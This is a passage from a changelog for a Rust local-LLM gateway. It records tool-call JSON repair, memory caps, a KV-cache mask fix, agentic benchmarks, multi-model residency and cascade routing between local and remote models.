setters (`mlx_rs::memory::set_cache_limit` / `set_memory_limit` / `set_wired_limit`, fork
`693f89ab`); rozum's `cap_mlx_memory()` (called at model load) caps them — `ROZUM_MLX_CACHE_GB`
(default 4) and `ROZUM_MLX_MEM_GB` (default total RAM − 8). The cache cap is the lever:
**a Qwen3-4B gateway serving 12 requests now peaks at 2.5 GB (was ~28 GB)** — the cache no longer
accumulates, so the cascade is gone and a shared per-model "load once" gateway is viable again.

Also, with the loose-JSON repair shipped, `ROZUM_MLX_CONSTRAIN` is back to **opt-in** (`=1`): the
repair recovers the common malformations on the fast path (Coder-7B agentic 2→4/5, constrain-off), so
the B=1 masked decode is only worth its cost for the rare case repair can't disambiguate. And the
agentic benchmark default model set is now just the 5 that actually do agentic coding (4B–35B) — the
weak (Qwen2.5-0.5B / Qwen3-0.6B / Llama-3.2-1B, `greet`-only even with repair) and template-less
(gemma, Phi-3, SmolLM2, Mistral-v0.3) models were deleted from cache + benchmark. `Cargo.toml`,
`src/mlx_native_backend.rs`, fork `mlx-rs/src/memory.rs`, `scripts/bench/agentic.sh`, `SPRINT.md`.

## serving — repair malformed tool-call JSON (recover calls with constrain OFF) + bigger timeouts
Completed: 2026-06-16

`serving::parse_loose_tool_calls` now **repairs** a malformed `{"name":…}` instead of dropping it.
The classic weak-model mistake is unescaped quotes inside a string value (`"content":"…println!("{}",
x)…"`), which breaks both `serde_json` and the brace scanner. When the strict parse finds nothing,
`repair_tool_object` does one tolerant scan that disambiguates a content `"` from a structural one by
lookahead — a `"` closes the string only if the next non-ws byte is `:` / `}` / `]` / EOF, or a `,`
followed by the next key's `"` — and escapes content quotes + raw control chars (so `println!("{}", x)`,
including the tricky `"{}"`-then-comma, is recovered). Runs only after a failed strict parse → no false
positives. **This makes weaker models reliable with `ROZUM_MLX_CONSTRAIN=0` (the fast path)** instead
of needing the B=1 masked decode: Coder-7B `build` now passes constrain-off (was a fail — lost the
call). Surfaced by the agentic benchmark. Also: `ROZUM_GEN_TIMEOUT_SECS` default 180 → **300** (more
headroom for slow/big quantized models); the bench `agentic.sh` drops the template-incompatible
`Mistral-7B-v0.3` from its default set and raises its run/gen timeouts. `src/serving.rs` (12 tests),
`src/gateway.rs`, `scripts/bench/agentic.sh`.

## mlx-native — stop streaming loose tool calls as text (fixes agentic re-emit loop) + constrain on by default
Completed: 2026-06-16

Two changes that, together with the earlier constrained-decode + mask fixes, make a small model run a
full agentic task **cleanly to completion**:

- **Don't leak a loose tool call as text.** The streamer suppressed only the `<tool_call>` envelope, so
  a loose ```json / `{"name":…}` tool call was emitted BOTH as raw text AND (at finalize) as a
  `tool_use`. The model then saw its own call twice in the next turn and kept re-emitting it — an
  infinite agentic loop that burned the whole timeout on an already-passing task. `BatchSeq` now
  suppresses loose tool markup too (`tool_markup_at` + a held-back trailing ``` fence in tool requests,
  flushed at finalize if it wasn't a call). Validated: Qwen2.5-Coder-7B `build` now finishes in 4 turns,
  `rc=0`, no loop (was: looped to the 500 s timeout) — clean `tool_use` blocks, `cargo run` → `olleh`.
- **`ROZUM_MLX_CONSTRAIN` is on by default** (`=0` to disable). The masked decode forces valid,
  schema-conforming tool-call JSON even from weaker models; the perf cost (B=1) is worth the
  reliability for the typical single-stream agentic use. `src/mlx_native_backend.rs`, 2 tests.

## mlx-native — constrained decoding also catches loose (markdown / bare) JSON tool calls
Completed: 2026-06-16

`ROZUM_MLX_CONSTRAIN` (the opt-in masked tool-decode) now activates not only on the trained Qwen
`<tool_call>` envelope but also on a **loose** `{"name":…,"arguments":…}` — bare or in a ```json fence
— that smaller models emit when driven by a foreign (Claude/OpenAI) tool schema. The constraint masks
the sampler to valid schema-conforming JSON, so the model **cannot** emit the malformed JSON it
otherwise tends to (e.g. unescaped quotes in a `"content"` arg of Rust code), which the parser had to
drop. `json_region` gains a fallback: when there is no `<tool_call>`, `find_loose_tool_json` locates a
`{` whose first key is `name` (so a `{` in prose / a code example isn't mistaken for a call) and
constrains from there. Validated: Qwen2.5-Coder-7B `build` went from `tool_uses=1` (2nd call lost to
bad JSON) to **9 valid tool calls** — it now writes both `Cargo.toml` and a correct `src/main.rs`.
(The masked path is B=1, hence still opt-in for the perf cost.) `src/mlx_native_backend.rs`, 1 test.

## mlx fork — fix multi-turn crash on qwen2 / llama prefix reuse (mask offset)
Completed: 2026-06-16

The agentic benchmark surfaced a real backend crash, not just model weakness: a 2nd-turn agentic
request to a **qwen2** (Qwen2.5 / Coder) or **llama** (Llama-3.2 / Mistral / Phi-3) model died with
`[broadcast_shapes] Shapes (T,T) and (1,H,T,N+T) cannot be broadcast` → HTTP 500, breaking the tool
loop. Cause: those two model forwards built the causal mask with `create_additive_causal_mask(T)` —
a `(T,T)` mask that **ignores the KV-cache offset**. With prefix reuse a continuation prefills `T>1`
new tokens against an `N`-token cache, so attention is `(B,H,T,N+T)` and the `(T,T)` mask can't
broadcast. `qwen3` / `qwen3_moe` already used the cache-aware `create_attention_mask(&h, cache, …)`
(hence 30B-A3B never crashed but Coder-7B did). Ported the same to qwen2 + llama in the vendored
mlx-rs fork (`838a39ab..bddd6feb`, branch `rozum-hybrid-decode`); `Cargo.toml` bumped to the new rev.
The no-cache single-turn path is byte-identical (offset 0 → same `(T,T)` causal mask), so no
regression. Validated: Coder-7B `build` no longer crashes on turn 3 (was rc=1 + 500, now rc=0, no
`broadcast_shapes`). Note: the crash and a small model's weak multi-step agentic ability are
independent — Coder-7B still only manages one tool call, but the backend no longer falls over.

## serving — robust tool-call parsing, unified in a shared module
Completed: 2026-06-16

New `src/serving.rs` holds the engine-agnostic tool-call parser; the MLX backend's whole-text
`parse_tool_calls` and the GGUF streaming detector's `tool_name` both call it now (the duplicated
body-parsing is gone — first slice of `extract-shared-serving-helpers`, L1). The parser is also
**robust to models that don't emit the trained `<tool_call>` envelope**: smaller models (4B–7B)
driven by Claude Code's / Codex's foreign tool schema fall back to a bare or ```json-fenced
`{"name":…,"arguments":…}`, which the old parser silently dropped — the agent then executed nothing.
A fallback now recovers those via a string-aware balanced-brace scan (so braces inside a `"content"`
arg don't unbalance it) with a strict `arguments`-is-object guard, and it runs **only** when there were
no native `<tool_call>` blocks, so a legitimate ```json example in a normal answer is never mistaken
for a call. The agentic benchmark proved it end-to-end: Qwen2.5-Coder-7B `build` went from `tool_uses=0`
(nothing created) to actually executing its `Write` call. `src/serving.rs` (8 unit tests),
`src/mlx_native_backend.rs`, `src/gguf.rs`, `src/lib.rs`.

## bench — agentic end-to-end benchmark (real `rozum launch` Claude Code / Codex)
Completed: 2026-06-16

`scripts/bench/agentic.sh`: drives a **real `rozum launch claude` / `rozum launch codex`** against a
local MLX model — the whole stack as a user runs it. Each run is a private in-process model
(`--dedicated`), so launch applies its Claude-Code prompt trimming and Codex provider config; every
agent flag is passed on the command line. For each `agent × model × task` it gives a real coding task
(trivial → hard, with tool use: `greet` / `build` / `fix` / `test` / `debug`, reusing the e2e tasks),
**verifies the result independently** of the agent (files exist, `cargo test` green, `cargo run --
hello` == `olleh`), and measures wall time, the whole process-tree peak RAM + CPU%, and the model's
resident footprint (`/usr/bin/time -l` on the rozum process). **Two independent timeouts** per the
intended design: `ROZUM_GEN_TIMEOUT_SECS` (engine, default 180) bounds a single model request; a
generous `RUN_TIMEOUT` (default 1200) bounds the whole task (many model calls + cargo builds, which
don't depend on any one request). Context defaults to the model max (auto, no `--n-ctx` cap).

Findings: verification is independent of the agent's exit (a run that exits non-zero, or is killed by
its timeout, still PASSes if the artifact is correct — Qwen3-30B-A3B `build` exited rc=1 but passed
with 31 tool calls). `rozum launch` already trims the Claude-Code prompt
(`CLAUDE_CODE_DISABLE_BUNDLED_SKILLS` / `_GIT_INSTRUCTIONS` / `_CLAUDE_MDS` / `_NONESSENTIAL_TRAFFIC`,
`DISABLE_NON_ESSENTIAL_MODEL_CALLS`), cutting footprint ~16.8 → ~13.4 GB for Qwen3-4B even at 2× the
context — **but the trim has a cost: weak 4B–7B models then emit tool calls as markdown JSON the gateway
can't parse and fail the agentic loop, while a strong MoE (30B-A3B) drives the full read/edit/run
loop.** CPU% is GPU-bound-low for the model (MLX runs on Metal) and mainly reflects the agent + cargo.
`results/` gitignored.

## gateway — generation inactivity timeout + local-model benchmark harness
Completed: 2026-06-16

A wedged in-process generation can no longer hang a client forever. A 13-model benchmark
(`scripts/bench`) surfaced it: under memory pressure the 35B-A3B's longest task stalled for ~4.5 h —
a single Metal eval thrashing swap blocks inside one FFI call, so the decode loop's per-token
`is_cancelled()` check never runs. The gateway now wraps **every backend stream** (all dialects,
streaming + non-streaming) in an inactivity timeout: if no event arrives within
`ROZUM_GEN_TIMEOUT_SECS` (default 180; `0` disables), it cancels the job and ends the stream with
`ModelError::Timeout` → HTTP 504 instead of hanging. The cancel lets the worker abandon the job the
moment its eval unblocks. Engine-agnostic (mlx-native, gguf, remote). `src/gateway.rs`,
`src/backend.rs`; 3 unit tests.

The **benchmark harness** (`scripts/bench/run.sh` + `tasks.jsonl`): 8 tasks of increasing difficulty,
per model — load time, peak physical-memory footprint (`/usr/bin/time -l`), TTFT (first content
token), pure decode rate (tok/s excluding prefill), and a heuristic answer-key PASS/FAIL. A per-model
warm-up request removes the cold-start blip; a per-request `curl --max-time` ceiling is the
harness-side backstop. Headline: MoE breaks the size→speed curve (Qwen3-30B-A3B 16 GB ≈104 tok/s,
faster than every dense 7B; dense-27B ≈15 tok/s); a cold hybrid/MoE first token costs up to ~33 s
(Metal kernel JIT + weight page-in). `results/` is gitignored (reproducible).

## portability — the durable core is Linux-buildable + CI-enforced
Completed: 2026-06-15

The "durable layer" portability thesis is now **verified, not folklore** (`portability-platform-
features`, durable-core part). `cargo build --no-default-features` builds **and tests** the whole
non-backend layer — the `ChatBackend` SPI, the gateway (with HTTP/remote backends), the agent
runtime, the cascade router, the concurrency layer, config, and the meeting room — with **no native
toolchain** (no Metal/Xcode), 271 tests. A new CI **`linux-core`** job (`ubuntu-latest`) runs exactly
that on every push, so a Linux regression in the durable layer fails CI. (One MLX-only test module
was gated on the `mlx-native` feature so `--no-default-features` test-compiles.) The macOS CI job now
also runs the tests.

Bare `cargo build` on Linux is **not** yet first-class — the native backends are Apple-Metal-bound
(mlx-sys; `llama-cpp-2 { features = ["metal"] }`), so a target-conditional default + a gguf-CPU/CUDA
path is a larger effort that can't be validated from macOS (tracked with `portability-cuda-gguf`).

Also backlog hygiene: closed several no-longer-developed items — `candle-real-streaming`,
`gguf-tool-use-non-qwen` (won't do; native MLX covers tool-use), `concurrency-preemption` (mistralrs
fork, mostly moot — mlx-native does continuous batched decode), and the superseded gguf-adapter
stubs. `.github/workflows/ci.yml`, `Cargo.toml`, docs. 282 (default) / 271 (no-default).

## gateway — install as an always-warm user service (+ closed streaming-output)
Completed: 2026-06-15

`rozum service {install,uninstall,start,stop,status}` registers the local gateway as a **user
service** — launchd on macOS, `systemd --user` on Linux — so it starts at login and is kept alive,
instead of the lazy-spawn + idle-exit default (`shared-gateway-service`). `start`/`stop` toggle the
running state (launchd `load`/`unload`, `systemctl --user start`/`stop`) without removing the
installed file; `install`/`uninstall` write/remove it. `--model` is repeatable / comma
(a cascade), with `--port/--n-ctx/--offline/--strategy`; `ROZUM_CASCADE`/`ROZUM_CONFIG` from the
installing shell are captured into the service environment so a named/JSON cascade keeps working.

The plist / unit **generation** is a pure, unit-tested library module (`src/service.rs` —
`launchd_plist`, `systemd_unit`, the install paths; XML-escaped values, `RunAtLoad`+`KeepAlive` /
`Restart=on-failure`). The binary writes the file and drives `launchctl` / `systemctl` (operator
runs it — it touches the real service manager). `docs/specs/shared-gateway-service.md`; 4 tests.

Also re-closed `streaming-output` (a backlog doc-edit lost in an earlier branch shuffle): the gateway
already streams token-by-token on all three dialects. 282/0.

## shared-gateway-multislot — warm idle eviction + persisted usefulness
Completed: 2026-06-15

The two finishing touches on the warm cache. **Idle-timeout eviction**: the gateway's lifecycle
watchdog now also sweeps warm secondary residents — `sweep_idle_warm` drops a warm model that's been
idle (no in-flight) past `unload_idle_secs`, freeing its RAM on a blocking thread (joins the `!Send`
worker), just like the primary's idle-unload. Each warm entry tracks its own last-activity (set on
request start, refreshed on lease drop) so a busy model is never swept. **Persisted usefulness**: the
per-model `UsageStats` is now opened at `$XDG_STATE_HOME/rozum/gateway/warm-usage.jsonl`, so the
frequency×recency ranking that decides which models stay warm survives a daemon restart (tests stay
in-memory).

`src/gateway.rs`; 2 new tests (sweep evicts a long-idle model, keeps a busy one). 278/0.

## shared-gateway-multislot — Phase 2: the warm cache (on by default)
Completed: 2026-06-15

The shared gateway can now keep **more than one model resident** so two clients hitting two
different local models don't thrash a single slot (`shared-gateway-multislot` Phase 2). It's an
**additive warm cache** layered on the untouched single-resident core, **on by default** (opt out
with `ROZUM_MULTISLOT=0`) and a **strict no-op for single-model traffic** — so the common
Claude-Code/Codex case is byte-for-byte unchanged.

`enter(req.model)` routes a request for a *different*, warmable model (a known cached local that
fits the memory budget) to a **warm secondary resident**, built through the existing backend builder;
admission and eviction run through the Phase-1 `resident::plan_residency` planner (keep the most
useful that fit, evict the least-useful *idle* ones, fall back to a primary swap when a model's too
big). A warm entry carries its **own in-flight counter**, decoupled from the primary `generating`,
so warm traffic can never hold up a primary swap/unload drain; eviction is idle-only and drops the
backend on a blocking thread (joins the `!Send` worker) like the existing unload. Any miss
(unknown/remote model, won't fit, build failure) cleanly falls back to the primary path.

`src/gateway.rs`; 4 tests via the mock-builder harness (serve-second-model, fall-back-when-too-big,
skip-unknown/remote, evict-idle-to-make-room). 276/0. **Real-model validation** (two real models
co-resident; eviction frees RAM) is the operator's to run — the spec lists the checklist. Deferred:
idle-*timeout* warm eviction (today freed only under pressure) and persisting `UsageStats`.

## concurrency — shared cross-resident GPU gate
Completed: 2026-06-15

The missing primitive for running more than one model on one GPU without oversaturating it
(`concurrency-multi-instance`, the core). Per-model admission bounds each backend's own concurrency,
but two *distinct* resident models each admitting up to their cap could together run 2× the GPU's
sweet-spot of concurrent prefills. A **process-wide GPU gate** — a semaphore sized to one GPU's
concurrent-prefill sweet spot (`DEFAULT_SEQS_CEILING`; `ROZUM_GPU_GATE` overrides, `0` disables) —
is now shared by every local (`admit_wrap`-ped) backend: each request acquires it *in addition to*
its per-model slot, so total concurrent local prefills across all residents stay bounded.

It's acquired **after** the per-model admit (so a request parked for its own slot never holds a
scarce GPU permit — no priority inversion), held for the request, and released on
completion/disconnect. It composes with the cascade residency lanes and the per-model adaptive
ceiling (just another `min()`), and is a **no-op for a single resident** (the gate ≥ the per-model
cap, so it never binds) — hence safe to leave on by default.

`src/concurrency.rs` (`global_gpu_gate`, `AdmittingBackend::with_gpu_gate`); 2 tests
(shared-across-two-backends, no-bind-below-size). 272/0.

## shared-gateway-multislot — Phase 2 design (live-daemon wiring)
Completed: 2026-06-15

The Phase-2 design for wiring the residency core into the live `Switchboard`
(`docs/specs/shared-gateway-multislot.md`). The approach is deliberately **additive + opt-in**: keep
the single-resident core (swap/drain/unload/idle) untouched and add a **warm cache** of secondary
residents gated by `ROZUM_MULTISLOT` (default off ⇒ byte-for-byte today's behavior). `enter(req.model)`
routes a known cached-local request to the warm cache; a warm entry has its own in-flight counter
(decoupled from the primary drain, so it can't deadlock a swap); admission/eviction goes through
`resident::plan_residency`; eviction is idle-only with the existing `spawn_blocking` drop care. The
spec calls out injectable weight/budget seams so the logic is mock-testable, and the exact
**real-model validation checklist** (two small models co-resident, eviction frees RAM, big-model
swap, flag-off regression).

Implementation is **deferred on purpose**: it changes the live serving path that backs Claude
Code / Codex, and its memory / `!Send`-worker-drop behavior can only be confirmed on the target
machine — so it's best written as small, individually-validated steps rather than one unvalidatable
big-bang. Phase 1 (the tested decision core, `src/resident.rs`) already shipped.

## docs hygiene — add-a-backend checklist + prompt policy
Completed: 2026-06-15

Two documentation items, no code. **Add-a-backend checklist** (`portability-new-backend-checklist`):
the recipe for a new runtime/hardware leaf is now written down in
`docs/specs/portability-and-the-backend-spi.md` — the 2 required `ChatBackend` methods (`chat`,
`context_window`), the opt-in hooks (`concurrency_capacity`, `count_tokens`, `label`), bring your own
template/tokenizer/cache, register it in `main.rs` + `config.rs::ACCEPTED_ENGINES`, test feature-free.

**Prompt policy** (`prompt-policy`, `docs/specs/prompt-policy.md`): a decision, not a feature. The
gateway is a transparent provider — it passes the client's own system prompt through unchanged and
does *not* inject per-model prompts (that would corrupt CC/Codex); raw is the default and only mode,
the lone shaping being the existing `--enable-thinking` toggle. Per-model style/persona belongs to
the caller (the agent runtime's `system` arg, room etiquette), not the gateway passthrough.

## concurrency — tokenizer-pluggable request cost (+ a char-vs-byte heuristic fix)
Completed: 2026-06-15

The admission cost estimate is now **tokenizer-accurate when a backend can provide it**, and its
fallback heuristic is fixed (`concurrency-cost-tokenizer`). `RequestCost::estimate(req,
count_tokens)` uses a new `ChatBackend::count_tokens(text) -> Option<usize>` hook (default `None`)
per text block, summed over the prompt (text, tool results, and rendered tool calls); the
`AdmittingBackend` passes its backend's `count_tokens`.

The fallback heuristic had a real bug: it estimated tokens from `str::len()` (**bytes**), so a
non-ASCII prompt — e.g. Cyrillic, where each char is ~2 UTF-8 bytes — was costed ~2× too high,
skewing the shortest-job-first admission order. It now counts **characters** (`chars().count() / 4`).

`src/concurrency.rs` + `src/backend.rs`; 3 tests. 270/0. The MLX/GGUF tokenizers live in `!Send`
worker threads, so wiring their exact `count_tokens` (a worker round-trip / cached cell) is a
follow-up; remote backends have no local tokenizer, so they stay on the heuristic.

## shared-gateway-multislot — adaptive residency, Phase 1 (decision core)
Completed: 2026-06-15

Toward serving more than one model behind the shared gateway **without thrashing**, the adaptive
decision core (`src/resident.rs`). The policy the user asked for: small requested models that fit
*and are statistically useful* stay co-resident; the least-useful idle model is evicted to make
room; a model too big to co-reside falls back to a swap (thrash is unavoidable for big models) — so
the gateway keeps the **best arrangement possible under the memory budget**.

`UsageStats` is a persisted (JSONL, replay-on-open) per-model request history; `ModelUsage::utility`
= request count × an exponential recency decay (1 h half-life), so frequent+recent models rank high
and stale ones decay out of the warm set. `plan_residency` is the pure, fully-tested planner: greedy
*keep the highest-utility models that fit* (always including the just-requested one), evict the rest
(idle only — a busy model is never dropped mid-stream), and flag `oversubscribed` when the request
can't co-reside (the caller swaps).

It's the **pure core** — reasons over `(model, weight, busy, utility)` only, no backends/daemon — so
it's fully unit-tested here (7 tests). Phase 2 (wiring it into the live `Switchboard`: a model-keyed
resident set, routing by `req.model`, per-model generating/idle-unload) is a separate step that
needs real-model daemon validation. `src/resident.rs`; 267/0.

## quick wins — CI smoke gate, README refresh, and `--offline`
Completed: 2026-06-15

Three small high-value items.

**CI** (`ci-smoke`): there was no CI at all. A GitHub Actions workflow now gates `master` push/PR —
`cargo build --lib --bin rozum` + `cargo test --lib` (feature-free, no Xcode/Metal) on `macos-latest`,
with cargo caching. Protects the pure-Rust core (SPI, gateway, agent runtime, cascade router,
concurrency, config — 260 tests) on every change.

**README** (`docs-bootstrap`): the README documented only the meeting-room half. Added a "Local LLM
gateway & model cascade" quickstart (the gateway, `rozum launch`, the picker, the cascade
model-list + `--strategy`), refreshed the project layout and the dev/test instructions.

**`--offline`** (`cascade-offline`): a new flag on `launch`/`gateway` that disables all remote/cloud
cascade tiers — use only local models. It sets `ROZUM_OFFLINE` (the spawned daemon inherits it);
`build_remote_tier` then skips every remote tier (dropped like any unbuildable tier — locals survive,
an all-remote cascade errors), and the launch picker hides the Anthropic + OpenAI entries.

`.github/workflows/ci.yml`, `README.md`, `src/main.rs`. 260/0.

## cascade — rename the `alwaysCheapest` strategy to `cheapest`
Completed: 2026-06-15

The user-facing strategy name is now just **`cheapest`** (config, `--strategy`, JSON/TOML) instead of
`alwaysCheapest`. `StrategyName::AlwaysCheapest` → `StrategyName::Cheapest`; serde serializes it as
`"cheapest"` and accepts the old `"alwaysCheapest"` via a `#[serde(alias)]` (so existing configs keep
working). `parse_cli` takes `cheapest`/`cheap`/`alwaysCheapest`. The internal runtime enum
`RoutingStrategy::AlwaysCheapest` is unchanged (descriptive, not user-facing). Docs/help updated. 1
new test. 260/0.

## cascade — repeatable --model + a --strategy flag
Completed: 2026-06-15

Two CLI ergonomics on top of the simple model-list path (`cascade-cli-ergonomics`).

`--model` is now **repeatable** on `launch` and `gateway`: `--model qwen3-4b --model claude-haiku-4-5
--model gpt-4o` builds the same cascade as the comma form `--model "qwen3-4b,claude-haiku-4-5,gpt-4o"`
(each value may itself be a comma list — `join_models` flattens and re-joins, then the auto-cascade
path orders them).

A new **`--strategy`** flag picks the cascade start-tier strategy — `classify` (default), `learned`,
or `alwaysCheapest` — without writing a full spec. It flows through `ROZUM_CASCADE_STRATEGY` (so a
spawned shared-gateway daemon inherits it) and overrides the strategy of whatever spec is built
(list, TOML, or env JSON). `StrategyName::parse_cli` parses it case- and separator-insensitively.

`src/main.rs` + `src/cascade/spec.rs`; 1 new test. 259/0.

## cascade — the simple path: just list models, rozum builds the cascade
Completed: 2026-06-15

Configuring a cascade no longer needs a full spec — **just name the models** and rozum auto-orders
and auto-policies them (`cascade-model-list`). `from_model_list(names)` classifies each name
(`classify_model_name`: `claude…` → native Anthropic, `gpt…`/`o1…`/`o3…` → OpenAI, everything else →
a local model) and orders them cheapest→most-capable — locals first (free, on-device) by parameter
size (MoE ranked by *active* params, the `Nbit` quant suffix ignored), then remotes by provider tier
(haiku/mini < sonnet/4o < opus/o1). The strategy defaults to `classify`, so simple requests start at
the cheapest tier and hard ones start higher.

Two ways in:
- **A comma-separated model string** — `--model "qwen3-4b,claude-haiku-4-5,gpt-4o"`, or a request's
  `"model"` — builds an auto-ordered cascade. One name = a plain model (not a cascade).
- **The launch picker** now lists hosted **Anthropic + OpenAI** models alongside local ones, and
  **multi-select** (e.g. `2 9 4`) forms a cascade from the chosen models.

`build_remote_tier` defaults the OpenAI endpoint (`https://api.openai.com/v1`) so a bare `gpt-4o`
resolves; `models::RECOMMENDED_REMOTE` is the picker's hosted-model catalog (you can also type any
exact model id). `src/cascade/spec.rs` + `src/models.rs` + `src/main.rs`; 2 new tests. 258/0.

## cascade — named configs in rozum.toml ([cascade.<name>] tables)
Completed: 2026-06-15

Cascade configs can now live in `rozum.toml` instead of an env var (`cascade-toml-config`), so a
named cascade survives a restart without re-exporting JSON. A `[cascade.<name>]` table is a
`CascadeSpec` — `strategy`, `max_escalations`, and `[[cascade.<name>.tiers]]` entries:

```toml
[cascade.default]
strategy = "classify"
max_escalations = 1
  [[cascade.default.tiers]]
  model = "mlx-community:Qwen3-4B-4bit"
  [[cascade.default.tiers]]
  model = "claude-haiku-4-5"
  location = "remote"
  api = "anthropic"
```

`model: "cascade"` selects `default`; `model: "cascade:<name>"` selects `<name>`.
`RuntimeConfig` gained a `cascades` map + `cascade_spec(name)`; the gateway's `load_cascade_spec`
checks the TOML table first and **falls back to the env JSON** (`ROZUM_CASCADE` /
`ROZUM_CASCADE_<NAME>`), so both paths work. `TierSpec`/`CascadeSpec`/`StrategyName` gained
`PartialEq`/`Eq` (so they can embed in the `Eq` `RuntimeConfig`).

`src/config.rs` + `src/main.rs`; 1 new test. 256/0. This closes the cascade-router's open follow-ups
— the feature is done end to end.

## cascade — Phase 7 follow-ups: adaptive judge threshold + persisted health
Completed: 2026-06-15

The two remaining Phase-7 pieces, both driven by the learned stats (`cascade-p7-adaptive`).

**Adaptive judge threshold.** A `(task-class, model)` whose historical accept-rate has earned trust
now gets a *more lenient* L2 judge — `StatsStore::is_trusted(…)` →
`CascadeBackend::effective_judge_threshold` lowers the configured threshold by `judge_trust_discount`
(default 0.1). So once a cheap model has proven itself on a class, we stop burning escalations
second-guessing it on a borderline judge score; a model with no track record keeps the strict base
threshold. Off with `judge_trust_discount = 0.0`.

**Health-pattern persistence.** Cooldowns now survive a restart. `HealthRegistry::open(path)` replays
a JSONL of health transitions (`HealthEvent` = a failure with its wall-clock cooldown deadline, or a
recovery; latest event per model wins). A cooldown still in the future is restored as an active
`Unavailable` entry — the `Instant` rebuilt from the persisted unix deadline — carrying its `fails`
count, so a remote whose hourly quota is exhausted stays parked across a daemon restart instead of
being re-probed immediately, and exponential backoff keeps escalating. Opt-in via
`CascadeConfig.health_path` (`None` = in-memory, unchanged).

`src/cascade/{stats,health,mod}.rs`; 4 new tests. 255/0. With this the cascade-router's learned track
is complete; the only open follow-up is a `rozum.toml [cascade]` config schema.

## cascade — Anthropic-native remote tier (Claude as the strong tier)
Completed: 2026-06-15

A cascade can now use **Claude natively** as a remote tier over Anthropic's `/v1/messages`, not just
through an OpenAI-compatible proxy (`cascade-anthropic-tier`). `TierSpec` gained `api: RemoteApi`
(`openai` default, `anthropic`). When a remote tier is `anthropic`, the gateway builds the native
`AnthropicHttpBackend` — endpoint defaults to `https://api.anthropic.com`, the key comes from
`ANTHROPIC_API_KEY` (required; the tier is skipped if it's absent, like any unbuildable tier);
OpenAI-compatible tiers default their key to `OPENAI_API_KEY`. `api_key_env` and `endpoint` override
the defaults either way.

So a frugal "local-first, Claude-on-escalation" cascade is now a one-liner:

```
ROZUM_CASCADE='{"tiers":[{"model":"mlx-community:Qwen3-4B-4bit"},
  {"model":"claude-haiku-4-5","location":"remote","api":"anthropic"}],"strategy":"classify"}'
```

`src/cascade/spec.rs` + `src/main.rs`; 2 new tests. 251/0.

## cascade — resource headroom: back off before the OOM (P9 signal set complete)
Completed: 2026-06-15

The last unfed Phase-9 signal is now live (`cascade-adaptive-headroom`): **free-memory headroom**, so
the adaptive loop backs concurrency off *before* an OOM instead of recovering from one.

`system_memory_headroom()` is a std-only, cached (~1s) probe — macOS `vm_stat`
(free+inactive+speculative+purgeable pages) over `sysctl hw.memsize` → a free-RAM fraction `[0,1]`.
On Apple Silicon's unified memory the GPU shares system RAM, so one system-wide figure applies to
every local backend; the probe lives in the feature-free concurrency layer (no MLX coupling) and
returns `None` off macOS (the signal is simply skipped). The `AdmittingBackend` feeds it on every
completed request; below the controller's `min_headroom` (0.15) it's a hard red and the admission
ceiling backs off.

The probe is **injectable** (`AdmittingBackend::with_headroom_probe`) — a clean seam for a
GPU-specific probe later and for deterministic tests. `src/concurrency.rs`; 2 new tests. 250/0.

With this, `ConcurrencySample` is **fully fed** — the per-model AIMD controller now reacts to
overload, throughput (success), latency (a per-token baseline → ratio), answer quality
(`report_quality`), and resource headroom. The cascade-router and its adaptive concurrency loop are
feature-complete.

## cascade — richer adaptive signals: latency + quality into the live loop
Completed: 2026-06-15

The adaptive concurrency loop (Phase 9) now reacts to two more signals beyond raw overload/success
(`cascade-adaptive-signals`), so it finds each model's sweet spot by *both* throughput and quality.

**Latency.** The `AdmittingBackend` times every request and tracks a low-concurrency `ms/token`
baseline (EWMA — the model's *unsaturated* speed). Under concurrency, a request's `per_token /
baseline` becomes the `latency_ratio`; a ratio over the controller's ceiling (a latency cliff —
GPU contention) backs the admission ceiling off. It's cost-normalized (per output token) with a
min-token floor, so prefill-dominated tiny responses don't add noise, and the baseline only moves on
unsaturated requests (which can't be "too slow").

**Quality.** A new `ChatBackend::report_quality(ok)` (default no-op; the `AdmittingBackend` overrides
it) lets a higher layer feed the grounded answer-quality verdict into the per-model controller. The
cascade calls it after each acceptance verdict — so a model whose answers get *rejected while running
concurrently* backs its ceiling off ("quality drops under load" closed into the live loop). No
cross-layer controller registry is needed: the backend already owns its controller, and a rejection
is fed as a quality-red `ConcurrencySample` (an accepted answer is a no-op — the throughput path
already rewards success).

`src/concurrency.rs` + `src/backend.rs` + `src/cascade/mod.rs`; 4 new tests. 248/0. The one remaining
`ConcurrencySample` field still unfed is local resource headroom (free mem/CPU), which needs
MLX-specific probing.

## cascade — adaptive concurrency goes live (AIMD ⇄ circuit-breaker reconciliation)
Completed: 2026-06-15

The Phase-9 AIMD controller now drives **real admission limits** — and it no longer fights the
circuit breaker (`cascade-adaptive-live`). Both used to move the same admission `limit`: the breaker
trips it down on an OOM and recovers it; the controller tunes the steady state. Run together they'd
stomp each other.

The fix is a clean split of roles. The controller owns the **ceiling**: `AdmissionScheduler::
set_ceiling` sets both the recovery `capacity` and the live `limit`. The breaker (`trip` /
`recover_step`) then operates as a *fast inner loop within `[1, ceiling]`* — an acute OOM still drops
the live limit instantly and drains in-flight work, but recovery can't climb back above what the
controller has learned the model sustains. The breaker handles sub-update transients; the controller
sets the steady state; neither overrides the other.

`AdmittingBackend` gained an opt-in `AdaptiveConcurrency` (`with_adaptive`): every completed request
feeds a `ConcurrencySample` and the controller drives `set_ceiling` — a clean run probes the ceiling
up, an overload/error backs it off. Adaptive backends **start serial** (limit 1) and open up only as
healthy traffic accumulates — measured, not assumed. Turned on with `ROZUM_ADAPTIVE_CONCURRENCY=1`
in `admit_wrap` (default off, so the static budgeted limit is unchanged).

v1 drives the loop from the overload + success signals; the richer signals already modeled in
`ConcurrencySample` (resource headroom, latency baseline, judge/exec-feedback quality) are the next
refinement. `src/concurrency.rs`; 4 new tests. 245/0.

## cascade — gateway request-surface wiring (`model: "cascade[:name]"`)
Completed: 2026-06-15

The cascade is now reachable from outside: a request with `model: "cascade"` (or
`"cascade:<name>"`) builds and runs a `CascadeBackend` through the normal gateway path
(`cascade-gateway-wiring`).

A serializable `CascadeSpec` describes a cascade — cost-ordered `TierSpec`s (`{model, location,
pool?, endpoint?, api_key_env?}`) plus `max_escalations` and a `strategy` name. `build_cascade(spec,
resolver)` turns it into a backend by handing each tier's model to a caller-supplied async resolver,
so the cascade module stays decoupled from how backends are constructed. The `main.rs` hook resolves
locals through this binary's normal build chain and remotes through the OpenAI-compatible HTTP
backend with the env-named API key. A tier that can't be built (a remote with a missing key or
endpoint) is **skipped**, not fatal — a partial config still runs; only an all-empty cascade errors.

Named specs load from the environment as JSON: `ROZUM_CASCADE` for the default `model: "cascade"`,
